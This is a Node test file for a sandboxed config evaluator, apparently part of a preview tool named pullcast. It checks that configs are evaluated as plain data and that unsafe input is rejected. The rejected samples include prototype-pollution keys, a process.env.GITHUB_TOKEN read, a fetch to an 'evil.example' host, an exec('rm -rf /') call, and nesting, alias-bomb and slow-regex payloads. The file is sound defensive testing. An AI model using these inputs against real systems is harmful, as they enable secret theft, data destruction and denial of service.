import assert from "node:assert/strict"
import { test } from "node:test"
import { ConfigError, type ConfigValue, evaluateConfig, FunctionMarker, PluginCall } from "../../src/config/evaluate.ts"

type Obj = Record<string, ConfigValue>

const header = `import { definePreview } from "pullcast"\nimport { qr } from "pullcast/plugins"\n`

test("evaluates the spec's example config as data and keeps functions unrun", async () => {
  globalThis.__pullcastRan = false
  const config = await evaluateConfig(`${header}
const port = 3000
export default definePreview({
  provider: "the-keep",
  apps: {
    web: {
      build: { dockerfile: "apps/web/Dockerfile" },
      port,
      env: { NEXT_PUBLIC_API_URL: "{{apps.api.url}}", NEG: -1 } as const,
      fields: [
        { label: "Admin", value: \`{{url}}/admin\` },
        async (ctx: unknown) => { globalThis.__pullcastRan = true; return [] },
      ],
      plugins: [qr()],
    },
  },
} satisfies object)
`)
  const web = (config as any).apps.web
  assert.equal(web.port, 3000)
  assert.equal(web.env.NEG, -1)
  assert.equal(web.fields[0].value, "{{url}}/admin")
  assert.ok(web.fields[1] instanceof FunctionMarker)
  assert.match(web.fields[1].source, /__pullcastRan = true/)
  assert.ok(web.plugins[0] instanceof PluginCall)
  assert.equal(web.plugins[0].name, "qr")
  assert.equal(web.plugins[0].options, null)
  assert.equal(globalThis.__pullcastRan, false)
})

const hostile: Record<string, string> = {
  "computed key": `export default { ["a" + "b"]: 1 }`,
  getter: `export default { get port() { return 1 } }`,
  "__proto__ key": `export default { __proto__: { polluted: true } }`,
  "quoted __proto__ key": `export default { "__proto__": { polluted: true } }`,
  "constructor key": `export default { constructor: 1 }`,
  "object spread": `const base = { a: 1 }\nexport default { ...base }`,
  "array spread": `const xs = [1]\nexport default [...xs]`,
  "local import": `import { apps } from "./apps"\nexport default { apps }`,
  "node import": `import { readFileSync } from "node:fs"\nexport default { x: readFileSync }`,
  "dynamic import": `export default { x: import("node:fs") }`,
  "process.env": `export default { token: process.env.GITHUB_TOKEN }`,
  "member access": `const a = { b: 1 }\nexport default { x: a.b }`,
  "template substitution": "const s = 'x'\nexport default { x: `${s}` }",
  "call of a non-import": `export default { x: fetch("https://evil.example") }`,
  "Object.fromEntries": `export default Object.fromEntries([["a", 1]])`,
  "unknown pullcast export": `import { exec } from "pullcast"\nexport default exec("rm -rf /")`,
  "default import": `import pullcast from "pullcast"\nexport default pullcast`,
  "let binding": `let x = 1\nexport default { x }`,
  "top-level side effect": `console.log("hi")\nexport default {}`,
  class: `export default class X {}`,
  regex: `export default { x: /a/ }`,
  "new expression": `export default { x: new Date() }`,
  "tagged template": "export default { x: String.raw`a` }",
  "duplicate key": `export default { a: 1, a: 2 }`,
  "no default export": `const a = 1`,
  "two default exports": `export default {}\nexport default {}`,
  "deep nesting": `export default ${"[".repeat(40)}${"]".repeat(40)}`,
  "huge array": `export default [${Array(1001).fill(0).join(",")}]`,
  "oversized source": `export default "${"a".repeat(300 * 1024)}"`,
  "deep brackets": `export default ${"[".repeat(100_000)}${"]".repeat(100_000)}`,
  "infinite number": `export default { port: 1e999 }`,
  "negative infinite number": `export default { port: -1e999 }`,
  "renamed unknown export": `import { exec as qr } from "pullcast/plugins"\nexport default { plugins: [qr()] }`,
  "invalid syntax": `export default {`,
}

for (const [name, source] of Object.entries(hostile)) {
  test(`rejects ${name}`, async () => {
    await assert.rejects(evaluateConfig(source), ConfigError)
  })
}

test("errors name the path and line", async () => {
  try {
    await evaluateConfig(`export default {\n  apps: {\n    web: { port: process.env.PORT },\n  },\n}`)
    assert.fail("expected an error")
  } catch (error) {
    assert.ok(error instanceof ConfigError)
    assert.equal(error.path, "apps.web.port")
    assert.equal(error.line, 3)
  }
})

test("the evaluated objects have no prototype", async () => {
  const config = (await evaluateConfig(`export default { apps: { web: {} }, toString: "x" }`)) as Obj
  assert.equal(config.toString, "x")
  assert.equal(Object.getPrototypeOf(config), null)
  assert.equal((config.apps as Obj).constructor, undefined)
})

test("objects shaped like markers stay plain data", async () => {
  const config = (await evaluateConfig(
    `export default { x: { kind: "function", source: "fetch()", line: 1 }, y: { kind: "plugin", name: "exec" } }`,
  )) as Obj
  assert.ok(!(config.x instanceof FunctionMarker))
  assert.ok(!(config.y instanceof PluginCall))
})

test("charges every use of a const, so aliasing cannot grow past the limits", async () => {
  const ref = (name: string) => Array(1000).fill(name).join(",")
  const bomb = `const a0 = [${ref("0")}]\nconst a1 = [${ref("a0")}]\nconst a2 = [${ref("a1")}]\nexport default a2`
  await assert.rejects(evaluateConfig(bomb), /too large/)
  const chain = ["const c0 = []"]
  for (let i = 1; i < 9000; i++) chain.push(`const c${i} = [c${i - 1}]`)
  await assert.rejects(evaluateConfig(`${chain.join("\n")}\nexport default c8999`), /nested too deeply/)
})

test("charges string length at every use of a const", async () => {
  const uses = Array(5)
    .fill(`[${Array(1000).fill("s").join(",")}]`)
    .join(",")
  await assert.rejects(evaluateConfig(`const s = "${"x".repeat(200_000)}"\nexport default [${uses}]`), /too large/)
})

test("brackets inside strings are plain data", async () => {
  const notes = Array.from({ length: 70 }, (_, i) => `"step ${i} (optional"`).join(", ")
  const config = (await evaluateConfig(`export default { notes: [${notes}] }`)) as Obj
  assert.equal((config.notes as string[]).length, 70)
})

test("long paths in errors are cut short", async () => {
  await assert.rejects(evaluateConfig(`export default { ${"k".repeat(2000)}: process.env }`), (error: ConfigError) => {
    assert.ok(error.path.length < 510)
    return true
  })
})

test("the timeout starts when a worker picks the config up", async () => {
  const slow = `export default () => /${"(?:(?<a>x)|(?<a>y))".repeat(13_000)}/`
  const results = await Promise.allSettled([
    evaluateConfig(slow, { timeoutMs: 400 }),
    evaluateConfig(slow, { timeoutMs: 400 }),
    evaluateConfig(`export default { a: 1 }`, { timeoutMs: 400 }),
  ])
  assert.equal(results[2].status, "fulfilled")
})

test("a reused const is copied, not shared", async () => {
  const config = (await evaluateConfig(`const base = { port: 3000 }\nexport default { api: base, web: base }`)) as Obj
  assert.deepEqual(config.api, config.web)
  assert.notEqual(config.api, config.web)
})

test("a config that breaks type stripping does not break the next one", async () => {
  const hostile = `export default ${"!".repeat(100_000)}1`
  await assert.rejects(evaluateConfig(hostile), ConfigError)
  await assert.rejects(evaluateConfig(hostile), ConfigError)
  assert.deepEqual({ ...((await evaluateConfig(`export default { a: 1 }`)) as object) }, { a: 1 })
})

test("a config that is slow to parse times out", async () => {
  const slow = `export default () => /${"(?:(?<a>x)|(?<a>y))".repeat(13_000)}/`
  await assert.rejects(evaluateConfig(slow, { timeoutMs: 500 }), /took longer than 500 ms/)
  assert.deepEqual({ ...((await evaluateConfig(`export default { a: 1 }`)) as object) }, { a: 1 })
})

declare global {
  var __pullcastRan: boolean
}
